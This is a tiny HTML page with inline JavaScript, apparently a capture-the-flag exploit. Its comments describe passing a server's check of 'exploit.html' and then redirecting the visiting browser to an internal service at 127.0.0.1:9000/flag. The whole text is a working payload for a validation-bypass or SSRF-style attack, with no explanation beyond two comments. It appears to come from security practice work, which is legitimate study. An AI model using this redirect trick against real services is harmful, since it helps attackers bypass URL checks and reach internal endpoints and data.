<script>
    // The server checks 'exploit.html' and sees a 200 OK.
    // The browser opens it, and THEN this JS runs.
    const path = "/flag"; 
    window.location.href = "http://127.0.0.1:9000" + path;
</script>
